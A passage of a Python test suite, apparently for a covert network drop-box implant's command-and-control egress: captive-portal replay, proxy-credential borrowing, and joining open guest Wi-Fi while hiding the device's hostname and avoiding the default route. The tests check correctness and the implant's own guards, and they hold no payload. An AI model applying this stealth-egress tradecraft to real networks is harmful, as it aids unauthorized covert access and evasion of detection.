        for host in ("10.0.0.1", "192.168.1.1:8080", "172.16.3.4",
                     "portal.corp.lan"):
            with self.subTest(allowed=host):
                beacon = self.beacon(borrow={"portal": {
                    "url": "http://%s/login" % host, "body": "a=1"}})
                asked = self.post(beacon)
                self.assertNotIn("[error]", beacon._exec_egress("portal"))
                self.assertEqual(len(asked), 1)

    def test_the_string_the_guard_judges_is_the_one_urllib_resolves(self):
        # Stated as the property rather than as a list of refusals,
        # because the refusals are over-determined: the charset check in
        # the shared rule happens to catch every authority the slicing
        # reader got wrong. What it does not do is make the two readers
        # the *same* reader -- and a guard that judges a different
        # string from the one the request goes to is one separator away
        # from being wrong again. `urlsplit` is what urllib uses.
        from urllib.parse import urlsplit

        judged = []

        def recorder(host):
            judged.append(host)
            return True

        for url in ("http://10.0.0.1/login?token=abc",
                    "http://8.8.8.8?x=/10.0.0.1/burn",
                    "http://8.8.8.8#/10.0.0.1",
                    "http://PORTAL.Corp.Lan:8080/login",
                    "http://172.16.3.4/cgi-bin/login#form"):
            with self.subTest(url=url):
                del judged[:]
                with mock.patch.object(beacon_mod,
                                       "_way_out_on_this_network", recorder):
                    beacon_mod.Beacon._replayable_portal(
                        {"portal": {"url": url, "body": "a=1"}})
                self.assertEqual(judged, [urlsplit(url).hostname],
                                 "the guard judged %r for %r"
                                 % (judged, url))

    def test_a_credential_for_a_proxy_off_this_network_is_not_usable(self):
        # The same rule on the other borrow verb: `where` is what the
        # session's proxy becomes, so a planted entry pointed every
        # later check-in at an address the attacker chose -- the team
        # server's name and SNI handed over, and the channel
        # blackholeable at will.
        for where in ("8.8.8.8:3128", "134744072:3128", "127.0.0.1:8899",
                      "0x08080808:3128"):
            with self.subTest(where=where):
                beacon = self.beacon(borrow={"credentials": [
                    dict(A_CREDENTIAL, where=where)]})
                answer = beacon._exec_egress("credential")
                self.assertIn("[error]", answer)
                self.assertIsNone(
                    beacon._proxy_session,
                    "the session was pointed at %r" % where)
                # And the refusal names the condition that was not met.
                # It listed four fields, all of which such an entry has,
                # so the sentence sent a reader to the capture when the
                # answer was where the proxy is.
                self.assertIn("on this network", answer,
                              "the refusal does not say why: %r" % answer)


# ── rung 3: its own radio ──


class RadioCase(RungCase):
    """A beacon whose radio commands are recorded instead of run."""

    LEASE = ("lease {\n  fixed-address 192.168.9.42;\n"
             "  option subnet-mask 255.255.255.0;\n"
             "  option routers 192.168.9.1;\n}\n")

    def a_lease(self, address="192.168.9.42", mask="255.255.255.0",
                router="192.168.9.1"):
        """A lease block, for a repeat that lands somewhere else."""
        return ("lease {\n  fixed-address %s;\n"
                "  option subnet-mask %s;\n"
                "  option routers %s;\n}\n" % (address, mask, router))

    def setUp(self):
        super().setUp()
        # The rung's pid file is `/run/raccoon-radio.pid` -- out of the
        # state directory on purpose, because a release signals whatever
        # pid that file names and the state directory survives a reboot.
        # A test may not write there, so the constant is this case's own
        # path and the real one is pinned by `test_docs`.
        self.kernel_rules = []
        self.kernel_addresses = {}
        # `{address: device}` for addresses on devices other than the
        # radio, which the device-less `ip -o addr show` lists: the
        # sweep's per-address device reading has no other way to be
        # driven for real.
        self.kernel_elsewhere = {}
        # And the routes in this rung's own table, as `ip route show
        # table 100` prints them -- without the table token, which that
        # command does not print. A test can seed an operator's own:
        # nothing reserves table 100.
        self.kernel_table_routes = []
        # Whether anything has ever put a route in that table: the
        # kernel answers `FIB table does not exist` with exit 2 until
        # something does, and goes on answering 0 with no output once
        # the route is gone again. A test that seeds the list has, by
        # construction, used the table.
        self.kernel_table_used = False
        # Every `(argv, timeout)` the fake was asked to run, for the one
        # test that adds the deadlines up against the unit's budget.
        self.radio_timeouts = []
        # What this host calls its routing tables, when it calls them
        # anything: iproute2 prints `lookup guest` for table 100 if
        # `rt_tables.d` names it, measured -- and a reader that matched
        # that word against `100` found none of its own rules.
        self.kernel_table_names = {}
        self.pid_path = os.path.join(self.state, "radio.pid")
        patcher = mock.patch.object(beacon_mod, "_WAY_OUT_RADIO_PID",
                                    self.pid_path)
        patcher.start()
        self.addCleanup(patcher.stop)
        # **And a sysfs tree with this case's radio in it**, for the
        # whole case rather than only where `sysfs()` is called. The
        # per-device readers ask the real `/sys/class/net` otherwise,
        # which is a different answer on a machine that has one: CI
        # (Linux) failed five of this class's tests that pass on a
        # macOS host, because the ledger's device check reads "does
        # `wlan0` exist" and on Linux the honest answer about the *real*
        # kernel is no. A fixture that asks the host about a device the
        # fixture invented is not a fixture.
        self.sysfs_root = os.path.join(self.root, "sysfs-case")
        os.makedirs(os.path.join(self.sysfs_root, "wlan0"), exist_ok=True)
        # `operstate` contradicts `flags` here too, for the reason
        # `sysfs()` gives: nothing reads it, and a reader that did would
        # answer backwards.
        for name, text in (("operstate", "up\n"), ("flags", "0x1002\n")):
            with open(os.path.join(self.sysfs_root, "wlan0", name),
                      "w") as handle:
                handle.write(text)
        patcher = mock.patch.object(beacon_mod, "_RADIO_SYSFS",
                                    self.sysfs_root)
        patcher.start()
        self.addCleanup(patcher.stop)

    def resolves_to_a_typed_hop(self, gateway):
        """Would the kernel refuse this gateway in this rung's table?

        A longest-prefix match over the seeded routes, because that is
        what the kernel does and what the shape of this answer rests on:
        the gateway is looked up **in table 100**, tos 0, and the
        install is refused iff the winning route is `broadcast`,
        `anycast` or `multicast`. Routes carrying a `tos` are skipped --
        they cannot match a tos-0 lookup -- and a route with no reachable
        destination word is skipped as unparseable rather than guessed
        at.

        Verified against a real kernel on thirteen seeded tables; the
        thirteen are listed in `_egress_nothing_to_work_on`'s radio
        branch, which declines the one case this answer is guaranteed
        for.
        """
        try:
            value = self.address_as_number(gateway)
        except ValueError:
            return False
        best, best_bits = None, -1
        for kept in self.kernel_table_routes:
            words = kept.split()
            if "tos" in words:
                continue
            kind = (words[0]
                    if words[:1] and words[0] in beacon_mod._RADIO_ROUTE_TYPES
                    else "")
            where = words[1:2] if kind else words[:1]
            if not where:
                continue
            if where[0] == "default":
                network, bits = 0, 0
            else:
                text, _, prefix = where[0].partition("/")
                try:
                    network = self.address_as_number(text)
                    bits = int(prefix) if prefix else 32
                except ValueError:
                    continue
            if bits > 32 or bits < 0:
                continue
            mask = ((1 << bits) - 1) << (32 - bits) if bits else 0
            if (value & mask) != (network & mask):
                continue
            if bits > best_bits:
                best, best_bits = kind, bits
        return best in ("broadcast", "anycast", "multicast")

    @staticmethod
    def address_as_number(text):
        """A dotted quad as an integer. Raises `ValueError` otherwise."""
        parts = text.split(".")
        if len(parts) != 4:
            raise ValueError(text)
        value = 0
        for part in parts:
            if not part.isdigit() or not 0 <= int(part) <= 255:
                raise ValueError(text)
            value = (value << 8) | int(part)
        return value

    def radio(self, beacon, fail_at=None, lease=None):
        """Record every argv, and answer as the kernel would.

        **Answer, and not `(0, "")` for everything.** The rollback asks
        the kernel which addresses this rung has on the interface -- the
        source rules at its own priority in its own table, and the
        prefixes `ip addr show` reports -- because every file-based
        answer to that question has been wrong: the newest lease block
        misses a repeat that landed elsewhere, and `dhclient` keeps only
        two blocks, so reading them all misses the third attempt of a
        deployment. A stand-in that replied with nothing to those two
        reads could not tell a rollback that removes two addresses from
        one that removes none. So this keeps the two tables the rung
        writes and reads them back.

        **Including the kernel's filtering and its rendering**, which is
        where the question was got wrong twice: `ip rule show table 100
        pref 29999` is answered by matching both, and the `lookup` word
        is a *name* when `kernel_table_names` says the host has one --
        iproute2 resolves it through `rt_tables.d`, and a reader that
        compared that word against `100` found none of its own rules.
        """
        ran = []
        # The kernel's two tables, which live on the **case** and not on
        # this call: they survive one attempt into the next, as a kernel
        # does, and a second `radio()` with empty ones would hide a
        # rollback that cannot see the first attempt's address.
        rules = self.kernel_rules
        addresses = self.kernel_addresses

        def route_key(spec):
            """A route's key as the kernel keys it, not as `ip` spells it.

            Destination, metric **and tos**. This was tos-blind, and it
            modelled the opposite of the kernel for the one shape that
            matters: measured, `default tos 0x04 via X` and `default via
            Y` coexist in one table and `ip route replace default via Z`
            touches only the second -- while this fake deleted both. So
            a test about an operator's tos-scoped policy route could not
            mean anything.
            """
            parts = spec.split()
            metric = (parts[parts.index("metric") + 1]
                      if "metric" in parts else "0")
            tos = (parts[parts.index("tos") + 1]
                   if "tos" in parts else "0")
            # **And a leading type word is not part of the key.** `ip
            # route show` prints `blackhole default` and the kernel keys
            # it exactly as `default`: measured, `ip route add default
            # via X table 100` beside one answers `File exists` and
            # `replace` destroys it. This fake read the type word as the
            # destination, so it modelled all four as a *different* key
            # -- the opposite of the kernel, and in the same direction
            # the metric-blind and tos-blind versions were wrong.
            # **From the code's own tuple, not a copy of it.** This
            # was the four fail-closed names, written when the constant
            # held four -- and the commit that took the constant to
            # eight left this behind. `broadcast`, `anycast` and
            # `multicast` were covered by accident, because the arm
            # below refuses those replaces outright, so the one name
            # this missed was `local`: the canonical TPROXY recipe, the
            # headline of that commit, and the one route the kernel
            # destroys that this fake kept. Measured on a real kernel:
            # `local default dev lo scope host` in table 100, then `ip
            # route replace default via X dev Y table 100`, and the
            # table holds only the unicast default afterwards.
            where = parts[0] if parts else ""
            if where in beacon_mod._RADIO_ROUTE_TYPES:
                where = parts[1] if len(parts) > 1 else where
            return (where, metric, tos)

        def entry_of(argv):
            # `(address, table, pref)`. A rule added with no priority
            # lands one below the lowest in use, which is what the
            # kernel does -- measured -- and is how an operator's own
            # rule in this rung's table stays out of its priority.
            return (argv[argv.index("from") + 1],
                    argv[argv.index("table") + 1] if "table" in argv
                    else "main",
                    argv[argv.index("pref") + 1] if "pref" in argv
                    else "29998")

        def rule_lines(table, pref):
            lines = []
            for address, rule_table, rule_pref in rules:
                if table is not None and rule_table != table:
                    continue
                if pref is not None and rule_pref != pref:
                    continue
                # An address seeded as `not <x>` is a **negated** rule,
                # printed `29999: not from <x> lookup 100` -- measured.
                # The address is in the same place either way, which is
                # the whole point: `index("from") + 1` reads it.
                selector = ("not from %s" % address[4:]
                            if address.startswith("not ")
                            else "from %s" % address)
                lines.append(
                    "%s:\t%s lookup %s\n"
                    % (rule_pref, selector,
                       self.kernel_table_names.get(rule_table, rule_table)))
            return "".join(lines)

        def host_sysfs():
            """A directory for every device this fixture's kernel names.

            The tree had `wlan0` and nothing else, so every device an
            operator's route runs through -- `eth9`, `mgmt0`, `lo` --
            read as "does not exist any more" to the replay's device
            check. That check only reached the sweep until the teardown
            was given the same guard; the fixture then had to answer for
            a host, not for one interface.

            Devices a *record* names are deliberately **not** created:
            a record naming a device that is gone is a case several
            tests are about.
            """
            # The devices this fixture's own `ip -o addr show` names,
            # so sysfs and `ip` agree about what this host has, plus
            # every device an operator's route in that table runs
            # through.
            named = ({"wlan0", "lo", "eth0"}
                     | set(self.kernel_elsewhere.values()))
            for spec in self.kernel_table_routes:
                words = spec.split()
                named.update(words[where + 1]
                             for where, word in enumerate(words)
                             if word == "dev" and where + 1 < len(words))
            for name in named:
                os.makedirs(os.path.join(self.sysfs_root, name),
                            exist_ok=True)

        def run(argv):
            # **The code's own rule for the deadline**, asked rather
            # than copied: this fake replaces `_radio_run`, so a default
            # of its own made every command look like 30 s whatever
            # `_radio_run` decided -- and the one test that adds the
            # deadlines up against the unit file's budget then measured
            # a teardown nobody runs. The signature follows the real
            # one, which takes no `timeout`: the parameter was dead at
            # all sixteen call sites.
            timeout = beacon.__class__._radio_deadline(list(argv))
            host_sysfs()
            ran.append(list(argv))
            # **And the deadline each command carries**, because the
            # teardown's worst case is the sum of them and the unit
            # file's `TimeoutStopSec` has to bound it. Recorded rather
            # than asserted here: one test adds them up.
            self.radio_timeouts.append((list(argv), timeout))
            # **The refusal first, and before the two reads as well.**
            # It used to sit under them, so a test could not model a
            # kernel that would not answer `ip -o addr show` -- which is
            # the reading the rollback's own sentence now rests on.
            if fail_at is not None and fail_at in " ".join(argv):
                return 1, "it refused"
            if argv[:3] == ["ip", "rule", "show"]:
                return 0, rule_lines(
                    argv[argv.index("table") + 1] if "table" in argv else None,
                    argv[argv.index("pref") + 1] if "pref" in argv else None)
            if argv[:4] == ["ip", "-o", "addr", "show"]:
                # Every address on the host when no device is named,
                # which is how the startup sweep finds the device a
                # marked address is on -- so the fixture leads with
                # somebody else's, the way a real host does. A reader
                # that took the first line found `eth0` and ran the
                # whole rollback against the wrong interface.
                lines = ["1: lo    inet 127.0.0.1/8 scope host lo\n",
                         "2: eth0    inet 10.77.0.9/22 scope global eth0\n"]
                # Addresses this test put on other devices, so the real
                # per-address reader can be driven rather than replaced.
                lines.extend(
                    "%d: %s    inet %s/24 scope global %s\n"
                    % (5 + index, device, address, device)
                    for index, (address, device)
                    in enumerate(sorted(self.kernel_elsewhere.items())))
                # And an IPv6 address on the radio, which every real
                # host has once the interface is up: the reader has to
                # skip `inet6` lines -- an IPv6 address does not keep an
                # IPv4 route and is not one of this rung's -- and it was
                # never shown one.
                lines.append("3: wlan0    inet6 fe80::1/64 scope link \\"
                             "       valid_lft forever\n")
                if "dev" in argv:
                    # One device's addresses, and **only** that
                    # device's: the fixture answered with the radio's
                    # whatever was asked, so a reader holding the wrong
                    # interface was handed the right answer anyway.
                    named = argv[argv.index("dev") + 1]
                    known = ({"lo", "eth0", "wlan0"}
                             | set(self.kernel_elsewhere.values()))
                    if named not in known:
                        # `Device "x" does not exist.`, **exit 1** --
                        # measured. This answered `(0, "")`, which the
                        # readers fold into "that device has no
                        # addresses": the one distinction the rollback's
                        # own sentence rests on, handed the wrong way
                        # round for the case it exists for.
                        return 1, 'Device "%s" does not exist.\n' % named
                    del lines[:]
                    if named != "wlan0":
                        return 0, "".join(
                            "%d: %s    inet %s/24 scope global %s\n"
                            % (5 + index, device, address, device)
                            for index, (address, device)
                            in enumerate(sorted(self.kernel_elsewhere.items()))
                            if device == named)
                lines.extend(
                    "3: wlan0    inet %s/%d scope global wlan0\n"
                    % (address, prefix)
                    for address, prefix in sorted(addresses.items()))
                return 0, "".join(lines)
            if argv[:3] == ["ip", "rule", "add"] and "from" in argv:
                entry = entry_of(argv)
                if entry not in rules:
                    rules.append(entry)
            elif argv[:3] == ["ip", "rule", "del"] and "from" in argv:
                entry = entry_of(argv)
                if entry not in rules:
                    # `RTNETLINK answers: No such file or directory`,
                    # **exit 2** -- measured. This answered 0, so the
                    # one reader of that status (the sweep's rule-only
                    # branch, which reports whether it could remove
                    # them) was pinned by nothing.
                    return 2, "RTNETLINK answers: No such file or directory\n"
                rules.remove(entry)
            elif argv[:3] == ["ip", "addr", "replace"] and len(argv) > 3:
                address, _, bits = argv[3].partition("/")
                addresses[address] = int(bits) if bits.isdecimal() else 24
            elif argv[:3] == ["ip", "addr", "del"] and len(argv) > 3:
                # **The prefix has to match**, which the kernel insists
                # on: `ip addr del 192.168.9.42/24` against a /22
                # answers "Address not found" and leaves it configured
                # -- measured. This dropped the prefix and deleted by
                # address alone, so the whole lease-prefix apparatus
                # this rung reasons about over five screens was pinned
                # only by the command *string* and no test in the suite
                # could fail a wrong-prefix delete.
                #
                # **And the device has to match too**: `ip addr del
                # <x>/<p> dev eth0` against an address on `wlan0`
                # answers "Cannot assign requested address" and leaves
                # it configured. The fixture was device-blind, so a
                # rollback that found the wrong interface -- which is
                # exactly what the startup sweep's device lookup can get
                # wrong -- came out of the suite looking like a clean
                # one.
                address, _, bits = argv[3].partition("/")
                named = (argv[argv.index("dev") + 1] if "dev" in argv
                         else "")
                if (named != "wlan0"
                        or addresses.get(address) != (int(bits)
                                                      if bits.isdecimal()
                                                      else None)):
                    # `Error: ipv4: Address not found.`, exit 2 --
                    # measured, for a wrong prefix and for a wrong
                    # device alike. The fake no-opped silently.
                    return 2, "Error: ipv4: Address not found.\n"
                if True:
                    addresses.pop(address, None)
                    # **And a device with no address left loses every
                    # route through it.** Measured, and measured again
                    # after a first version of this fixture modelled it
                    # as *gateway reachability*: with only an unrelated
                    # `172.31.0.5/24` left on the device, `default via
                    # 192.168.9.1 dev <dev>` **stayed**, gateway
                    # unreachable and all -- and with the device's last
                    # address gone, every route through it went, in
                    # every table. Per device and per last address, not
                    # per subnet. The wrong model made the suite predict
                    # a clean table where the kernel leaves a route.
                    if not addresses:
                        for spec in list(self.kernel_table_routes):
                            parts = spec.split()
                            if ("dev" in parts
                                    and parts[parts.index("dev") + 1]
                                    == named):
                                self.kernel_table_routes.remove(spec)
            elif argv[:4] == ["ip", "route", "show", "table"]:
                if not self.kernel_table_routes and not self.kernel_table_used:
                    # **A table nothing has ever used does not exist**:
                    # `ip route show table 100` answers `Error: ipv4:
                    # FIB table does not exist.` with exit 2 until a
                    # route is put there -- measured -- and that is the
                    # first deployment of every drop box. This fake
                    # answered 0 with no output, so the reader that has
                    # to tell "empty" from "could not be asked" was
                    # never shown the shape it exists for. A table that
                    # has *held* a route keeps existing when the route
                    # goes, which is why the flag is not just
                    # `kernel_table_routes`.
                    return 2, ("Error: ipv4: FIB table does not exist.\n"
                               "Dump terminated\n")
                # As `ip` prints it: a multipath route's legs go on
                # tab-indented continuation lines, which is why a
                # per-line reader cannot see their devices.
                return 0, "".join(
                    "%s\n" % spec.replace(" nexthop ", "\n\tnexthop ")
                    for spec in self.kernel_table_routes)
            elif argv[:3] == ["ip", "route", "replace"] and "table" in argv:
                # **`ip`'s parser first, and it refuses things.** This
                # fake took `argv[3:argv.index("table")]` as the spec
                # and then installed it, whatever it was -- so it
                # accepted two command shapes the real `ip` rejects
                # outright, and every test of this rung's replay was a
                # transcription of the argv rather than a measurement of
                # it. Both measured on iproute2 6.1.0.
                rest = argv[3:]
                where = rest.index("table")
                if "nexthop" in rest[:where]:
                    # A multipath spec runs to the end of the line: `ip`
                    # parses left to right and a `table` token after a
                    # `nexthop` is a syntax error, **exit 255**. So the
                    # table has to come first, and a reader that
                    # appended it could never put a multipath route
                    # back.
                    return 255, ('Error: "nexthop" or end of line is '
                                 'expected instead of "table"\n')
                spec = " ".join(rest[:where] + rest[where + 2:])
                parts = spec.split()
                if "nhid" in parts and ("via" in parts or "dev" in parts):
                    # `ip route show` prints a nexthop-object route as
                    # `default nhid 7 via 10.0.0.1 dev d0` -- the id and
                    # the resolved hop together -- and handing that back
                    # is **exit 2**: the two are mutually exclusive, so
                    # the spec `ip` prints is not a spec `ip` takes.
                    return 2, ("Error: Nexthop specification and nexthop "
                               "id are mutually exclusive.\n")
                if "via" in parts and self.resolves_to_a_typed_hop(
                        parts[parts.index("via") + 1]
                        if parts[-1] != "via" else ""):
                    # **The kernel validates the gateway inside this
                    # table**, and refuses iff the best match for it is
                    # a `broadcast`, `anycast` or `multicast` route:
                    # `Error: Nexthop has invalid gateway.`, exit 2.
                    #
                    # This arm was "some kept route's *second* word is
                    # `default` and its first is one of the three",
                    # which is wrong three ways against the kernel --
                    # measured. It refused `broadcast default tos 0x04`
                    # (rc 0: a tos route cannot match a tos-0 lookup),
                    # refused a typed default with a connected route
                    # beside it (rc 0: the more specific route wins the
                    # lookup), and **accepted** `broadcast 10.9.0.0/24`
                    # covering the gateway (rc 2). The commit that
                    # wrote it is titled "a fixture that refuses what
                    # `ip` refuses", and a fixture modelling the
                    # opposite of the kernel is the root of four of
                    # this branch's Criticals.
                    return 2, "Error: Nexthop has invalid gateway.\n"
                # **Keyed as the kernel keys a route**: destination,
                # table, metric and tos -- not the device, not the
                # gateway. The first form of this fake appended unless
                # the whole string was already there, so it modelled no
                # key at all and the test written to catch an install
                # eating an operator's route could not fail.
                key = route_key(spec)
                self.kernel_table_routes[:] = [
                    kept for kept in self.kernel_table_routes
                    if route_key(kept) != key]
                self.kernel_table_routes.append(spec)
                self.kernel_table_used = True
            elif argv[:3] == ["ip", "route", "del"] and "table" in argv:
                wanted = " ".join(argv[3:argv.index("table")])
                # And a `del` is refused unless it names the route: the
                # kernel answers "No such process" for a gateway that
                # does not match -- **exit 2**, measured, and this fake
                # returned 0 for every `del` while its own comment said
                # otherwise. The one reader of that status is the
                # retirement of the displaced-route record, so a fake
                # that always succeeds is a fake that cannot fail the
                # test for it.
                if wanted not in self.kernel_table_routes:
                    return 2, "RTNETLINK answers: No such process\n"
                self.kernel_table_routes.remove(wanted)
            elif argv[:4] == ["ip", "route", "flush", "table"]:
                # **Nothing in `beacon.py` runs this**, and a test says
                # so: the rollback flushed the table once, which deletes
                # every route an operator has in it on devices this rung
                # has never named. The arm is kept because a fake that
                # answered `(0, "")` to a flush would model the opposite
                # of the kernel on the day something ran one again --
                # which is how three of this machine's defects started.
                self.kernel_table_routes[:] = []
            elif (argv[:3][:2] == ["ip", "link"] and argv[2:3] == ["set"]
                  and argv[-1] in ("up", "down")):
                # **And the link state changes**, which this fake left
                # inert: `_radio_is_up` reads sysfs, so after an `ip
                # link set wlan0 up` the fixture still said "down" --
                # which made `_radio_raised` False on every path and the
                # whole "down only if this rung raised it" ruling
                # unreachable from a test.
                root = getattr(beacon_mod, "_RADIO_SYSFS", "")
                where = os.path.join(root, argv[3], "flags")
                if os.path.exists(where):
                    with open(where, "w") as handle:
                        handle.write("0x1003\n" if argv[-1] == "up"
                                     else "0x1002\n")
            if argv[0] == "dhclient":
                for index, token in enumerate(argv):
                    # The **acquire** writes the lease, and only it: the
                    # release has no lease to record when the file is
                    # gone, and a fake that wrote one on every call made
                    # the file reappear under the rollback -- which hid
                    # whether the rollback uses the address it was given
                    # or only the file.
                    if token == "-lf" and "-1" in argv:
                        Path(argv[index + 1]).write_text(
                            self.LEASE if lease is None else lease)
                        os.chmod(argv[index + 1], 0o644)
                    # As the real client does: the pid file is written
                    # fresh, so it comes back 0644 however it was left --
                    # which is why the chmod is at the acquire as well as
                    # at the release.
                    if token == "-pf" and "-1" in argv:
                        Path(argv[index + 1]).write_text("4242\n")
                        os.chmod(argv[index + 1], 0o644)
            return 0, ""

        patcher = mock.patch.object(beacon, "_radio_run", run)
        patcher.start()
        self.addCleanup(patcher.stop)
        return ran

    def onboard(self, beacon, iface="wlan0"):
        patcher = mock.patch.object(beacon, "_radio_iface",
                                    lambda: (iface, ""))
        patcher.start()
        self.addCleanup(patcher.stop)

    def open_ssid(self, name="GuestWifi"):
        return {"ssids": [{"ssid": "CorpSecure", "open": False},
                          {"ssid": name, "open": True}]}


class TestTheRadioVerb(RadioCase):
    def test_with_no_onboard_radio_it_declines_and_names_that(self):
        beacon = self.beacon(tap=self.open_ssid())
        with mock.patch.object(beacon, "_radio_iface",
                               lambda: (None, "no wireless interface")):
            answer = beacon._exec_egress("radio")
        self.assertIn("[error]", answer)
        self.assertIn("no wireless interface", answer)

    def test_a_usb_adapter_is_refused_on_the_power_budget(self):
        # 802.3af gives this device about 13 W and it is already bridging
        # and capturing. Raspberry Pi's own note on that class of HAT says
        # it is not quite enough for the hungriest USB peripherals, and
        # hardware/OPEN_QUESTIONS.md adds: this board is that case.
        beacon = self.beacon(tap=self.open_ssid())
        with mock.patch.object(
                beacon, "_radio_iface",
                lambda: (None, "wlan1 is a USB adapter and the 13 W budget "
                               "refuses one")):
            answer = beacon._exec_egress("radio")
        self.assertIn("[error]", answer)
        self.assertIn("USB", answer)
        self.assertIn("13 W", answer)

    def test_with_no_open_ssid_in_the_document_it_declines(self):
        beacon = self.beacon(tap={"ssids": [{"ssid": "CorpSecure",
                                             "open": False}]})
        self.onboard(beacon)
        answer = beacon._exec_egress("radio")
        self.assertIn("[error]", answer)
        self.assertIn("CorpSecure", answer)

    def test_without_a_document_it_declines(self):
        beacon = self.beacon()
        self.onboard(beacon)
        self.assertIn("[error]", beacon._exec_egress("radio"))

    def test_it_associates_and_scopes_the_route_to_this_implant(self):
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        ran = self.radio(beacon)
        answer = beacon._exec_egress("radio")

        self.assertNotIn("[error]", answer)
        joined = [" ".join(argv) for argv in ran]
        self.assertIn("ip link set wlan0 up", joined)
        self.assertTrue(any("iw dev wlan0 connect GuestWifi" in line
                            for line in joined), joined)
        # `replace` and not `add`, both of them: a second attempt is the
        # ordinary case -- no verb tests its own result -- and `add`
        # answers "File exists", which used to roll the working
        # association back on top of itself.
        self.assertIn("ip addr replace 192.168.9.42/24 dev wlan0", joined)
        self.assertIn("ip route replace table 100 default via 192.168.9.1 "
                      "dev wlan0", joined)
        self.assertIn("ip rule add from 192.168.9.42 table 100 pref 29999",
                      joined)
        # And the rule is removed before it is added, because `ip rule
        # add` has no `replace` and stacks silently.
        self.assertLess(joined.index("ip rule del from 192.168.9.42 "
                                     "table 100 pref 29999"),
                        joined.index("ip rule add from 192.168.9.42 "
                                     "table 100 pref 29999"))
        # Nothing flushes the interface: an operator's management address
        # on the onboard radio is not this rung's to delete.
        self.assertNotIn("ip addr flush dev wlan0", joined)
        self.assertIn("GuestWifi", answer)
        self.assertIn("192.168.9.42", answer)
        self.assertIn("Not a test", answer)

    def test_it_never_takes_the_global_default_route(self):
        # The predecessor design's hardest anti-goal: an implant that
        # strands itself off the path it still has.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        ran = self.radio(beacon)
        beacon._exec_egress("radio")
        for argv in ran:
            line = " ".join(argv)
            if "default" in line:
                self.assertIn("table", line,
                              "a route with no table is the global one: %r"
                              % line)
            self.assertNotIn("dhclient -nw", line)

        # And the dhclient invocation itself, which is the part the argv
        # list above cannot show: the route in question would be installed
        # by `dhclient-script`, not by this process. `-sf /bin/true` is
        # the nine characters that stop it, and nothing asserted them --
        # delete them and the implant strands itself the first time this
        # rung fires, with nothing red.
        # Two of them: the release of whatever a previous attempt left --
        # `dhclient` overwrites a pid file rather than refusing to start
        # beside a live client, so without this each repeat of the rung
        # orphaned a daemon -- and then the acquire.
        dhclient = [argv for argv in ran if argv and argv[0] == "dhclient"]
        self.assertEqual([argv[1] for argv in dhclient], ["-r", "-1"], ran)
        for argv in dhclient:
            with self.subTest(argv=argv):
                self.assertIn("-sf", argv)
                self.assertIn("/bin/true", argv)
                # **And no name.** Debian's dhclient.conf sends the
                # system hostname in option 12, measured against a real
                # server: the cover name out of `configs/raccoon.yaml`
                # on a guest WLAN, under a MAC whose digits do not match
                # it. An empty config file is the whole of the fix, and
                # the lease still carries the address, the mask and the
                # router.
                self.assertEqual(argv[argv.index("-cf") + 1], "/dev/null",
                                 "this client announces the device's "
                                 "hostname to the network it is hiding on")
        acquire = dhclient[-1]
        self.assertEqual(acquire[acquire.index("-sf") + 1], "/bin/true",
                         "dhclient's own script installs a default route, "
                         "which is the one thing this rung may never do -- "
                         "and answers a *release* with `ip -4 addr flush`, "
                         "which would take an operator's own address off "
                         "the interface")
        self.assertIn("-1", acquire,
                      "one attempt and then give up: this runs on the "
                      "beacon's thread")

    def test_every_radio_command_has_a_deadline(self):
        # A deadline per command, which is what this rung actually has:
        # it runs on the beacon's own thread, so a `dhclient` that never
        # returned would cost the implant its loop. It is **not** a time
        # box on the association, which nothing here ends -- see
        # `docs/WAY_OUT.md`, which says so rather than implying otherwise.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        boxed = []

        def run(argv):
            # The real `_radio_run` takes no `timeout`, so neither does
            # this: what it records is the rule's answer for each
            # command, which is the only deadline there is.
            boxed.append(type(beacon)._radio_deadline(list(argv)))
            if argv[0] == "dhclient":
                for index, token in enumerate(argv):
                    if token == "-lf":
                        Path(argv[index + 1]).write_text(self.LEASE)
            return 0, ""

        with mock.patch.object(beacon, "_radio_run", run):
            beacon._exec_egress("radio")
        self.assertTrue(boxed)
        for timeout in boxed:
            self.assertIsNotNone(timeout)
            self.assertLessEqual(timeout, 60)

    def test_a_rollback_that_could_not_take_the_address_off_says_so(self):
        # The sentence this method returns **is** the trail's `outcome`,
        # and the `True` beside it is what makes rung 4 say the radio rung
        # went first. It said "every step the rung could have taken has
        # been rolled back" without reading one exit status -- while the
        # case it agonises over in its own comments is an `ip addr del`
        # the kernel refuses, which leaves the leased address configured
        # with its lease already released: a duplicate address on an open
        # network from a device impersonating an IP phone.
        #
        # The exit status is the wrong question -- a delete of something
        # that is not there is a non-zero exit and nothing else -- so the
        # answer is read back from the kernel, and this case is the one
        # where the *rule* came off and the address did not, which the
        # rule reader alone cannot see.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        # A second attempt the kernel refuses every address operation of:
        # `ip addr replace` fails, so the rung rolls back, and `ip addr
        # del` fails too -- which is the shape this is about. One
        # fragment covers both because that is one kernel saying no.
        self.radio(beacon, fail_at="ip addr")

        with self.assertLogs("raccoon.c2", level="WARNING") as logs:
            answer = beacon._exec_egress("radio")

        self.assertIn("[error]", answer)
        self.assertNotIn("has been rolled back", answer)
        self.assertIn("still reports 192.168.9.42 on wlan0", answer)
        self.assertIn("lease released", answer)
        self.assertIn("192.168.9.42", "\n".join(logs.output))
        self.assertEqual(self.kernel_addresses.get("192.168.9.42"), 24,
                         "this test is not reproducing the case it is about")
        # And the flag rung 4 reads: it must not say the radio rung went
        # first when the radio still holds the address.
        _answer, rolled = beacon._radio_rollback_report(
            "wlan0", "192.168.9.42", "a later outage")
        self.assertFalse(rolled)

    def test_a_leased_address_with_no_rule_is_still_this_rungs(self):
        # The state the rule reader cannot see, and the one the rung's
        # own failure mode produces: the `ip rule del` succeeded and the
        # `ip addr del` did not -- the kernel refused it, or the prefix
        # read failed so there was no length to delete at. The address
        # is then on the radio with no rule into this rung's table, so a
        # reader keyed on the rules reports the interface clean on the
        # *next* pass, with the lease already released. The lease file is
        # the record this rung keeps for exactly that question.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        # The kernel as the first rollback left it: the address on, the
        # rule off.
        self.kernel_rules[:] = []
        ran = self.radio(beacon)

        answer, rolled = beacon._radio_rollback_report(
            "wlan0", None, "a later outage")

        joined = [" ".join(argv) for argv in ran]
